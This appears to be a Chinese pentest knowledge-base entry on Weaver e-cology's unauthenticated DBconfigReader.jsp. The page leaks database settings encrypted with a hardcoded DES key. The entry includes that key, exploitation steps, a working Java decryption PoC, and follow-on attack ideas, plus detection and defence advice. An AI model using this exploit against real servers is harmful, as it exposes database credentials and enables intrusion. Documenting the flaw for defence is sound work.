---
id: web-java-component-weaver-ecology-dbconfigreader-des-config-leak
title: 泛微 e-cology /mobile/DBconfigReader.jsp 未授权输出硬编码 DES 密钥加密的数据库配置：解密得 JDBC 账号口令
type: scenario
domain: web
path: web/java/component
technique: weaver-ecology-dbconfigreader-des-config-leak
tags:
- weaver
- ecology
- oa
- information-disclosure
- des
- hardcoded-key
- jdbc
- credential-leak
cve: []
severity: high
confidence: high
affected_versions: 泛微 e-cology 8.0、9.0（原文称"包括不限于"）
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1251
  verified_at: '2026-12-14T13:25:35+08:00'
  notes: 已对照原文与全部8张图片核对：/mobile/DBconfigReader.jsp 源码硬编码 keyString=1z2x3c4v5b6n，DES 加密 url/user/password/logintype 后直接输出；exp 去响应前10字节解密得 jdbc:oracle:thin:@…:1521:orcl 及账号口令；目标改密钥时 BadPaddingException 与原文一致。affected_versions 已按原文『包括不限于8.0、9.0版』写入。
url: /docs/web/java/component/web-java-component-weaver-ecology-dbconfigreader-des-config-leak/
draft: false
kb_aliases:
- DBconfigReader.jsp
- 泛微 e-cology 数据库配置泄露
- ecology DB config leak
- 泛微 OA 数据库口令泄露
- Weaver DBconfigReader
---

## 一句话结论

泛微 e-cology 的 `/mobile/DBconfigReader.jsp` 未授权可访问，页面用硬编码 DES 密钥 `1z2x3c4v5b6n` 把数据库连接配置（url、user、password、logintype）加密后直接写入响应；攻击者用该密钥解密响应前 10 字节之后的内容，即得到数据库 JDBC 地址与账号口令。

## 原理

- JSP 源码从配置读取 `weaver.ecology.url`、`weaver.ecology.user`、`weaver.ecology.password`、`weaver.authentic`，拼成 `url=<url>,user=<user>,password=<password>,logintype=<type>` 字符串，再按字节做 DES 加密：`DESKeySpec("1z2x3c4v5b6n".getBytes())` → `SecretKeyFactory.getInstance("DES")` → `Cipher.getInstance("DES")`（ENCRYPT_MODE），密文经 ServletOutputStream 直接输出。
- 密钥硬编码在 JSP 中，任何能看到源码或反编译字节码的人都能拿到；DES 是对称可逆算法，固定密钥意味着这层"加密"不提供任何机密性，只是编码。
- 该页面没有登录/权限校验，未认证用户可直接请求，机密数据与解密密钥位于同一未授权接口的两侧。
- 原文 exp 的处理是去掉响应前 10 字节（`subBytes(res1,10,res1.length-10)`）后再解密，说明响应前部有 10 字节额外内容；不同版本/部署的前缀长度可能不同，可按 PKCS5 填充是否合法调整偏移。

## 触发条件

- 目标为泛微 e-cology（原文影响 8.0、9.0，包括不限于），`/mobile/DBconfigReader.jsp` 存在且未做访问控制。
- 响应返回二进制/乱码（DES 密文），而不是登录页或 404。
- 密钥为默认值 `1z2x3c4v5b6n`；若被修改，解密会报 BadPaddingException（原文遇到过），需要另找密钥（源码、其他泄露点或弱密钥猜测）。

## 利用步骤

1. 直接请求 `http://target/mobile/DBconfigReader.jsp`，确认返回非文本乱码（DES 密文）。
2. 取响应字节，去掉前 10 字节，剩余字节作为 DES 密文。
3. 用密钥 `1z2x3c4v5b6n` 做 DES 解密（JCE 默认 `DES/ECB/PKCS5Padding`）。
4. 得到 `url=jdbc:...,user=...,password=...,logintype=...`，即数据库连接串与账号口令。
5. 若数据库端口可达，用该账号连接数据库；不可达时至少已泄露敏感配置，可结合其他接口/口令复用继续攻击。

## PoC

```java
String url = target + "/mobile/DBconfigReader.jsp";
byte[] res = EntityUtils.toByteArray(httpGetResponse.getEntity());
byte[] data = Arrays.copyOfRange(res, 10, res.length);   // 原文 exp：去掉前 10 字节
DESKeySpec dks = new DESKeySpec("1z2x3c4v5b6n".getBytes());
SecretKey key = SecretKeyFactory.getInstance("DES").generateSecret(dks);
Cipher cipher = Cipher.getInstance("DES");
cipher.init(Cipher.DECRYPT_MODE, key);
System.out.println(new String(cipher.doFinal(data)));
```

原文实测输出形如 `url=jdbc:oracle:thin:@<host>:1521:orcl,user=<user>,password=<password>,logintype=ldap`（截图中账号口令已打码）。

## 变体与关联

- 密钥非默认：原文第三个坑为目标使用不同密钥导致 BadPaddingException；此时需从 JSP 源码、其他文件读取漏洞或配置泄露中取密钥。
- 同族产品：致远 A8、蓝凌、通达等 OA 也有数据库配置路径/接口泄露，见 [[pentest-lateral-movement-oa-config-file-credential-harvest]]。
- 泛微其他未授权接口：[[web-java-component-weaver-ecology-bshservlet-invoker-rce]]、[[web-java-component-weaver-ecology-clusterupgrade-upload-jsp-webshell]]、[[web-java-component-weaver-ecology-jdbc-socketfactory-memshell]]、[[web-java-component-weaver-ecology10-dataconn-jdbc-h2-init-rce]]、[[web-java-component-weaver-e10-addmysqlmonitor-jdbc-local-infile-read]]。
- 拿到数据库口令后可进一步做 JDBC 反连/提权（如 H2 init、MySQL LOAD DATA LOCAL INFILE）或横向复用口令。

## 检测与防御

- 检测：`/mobile/DBconfigReader.jsp` 的未授权访问日志；响应为二进制/乱码的 JSP 访问；资产测绘中暴露的该路径。
- 防御：删除该 JSP 或限制仅内网/管理端访问；为 `/mobile` 目录加认证；不要在前端可访问代码中硬编码密钥，敏感配置改由服务端环境变量/密钥管理提供；升级官方补丁；数据库账号最小权限，禁止应用账号从非应用网段登录。
- 临时缓解：WAF 拦截 `/mobile/DBconfigReader.jsp`，网络层限制 1521/3306 等数据库端口暴露。
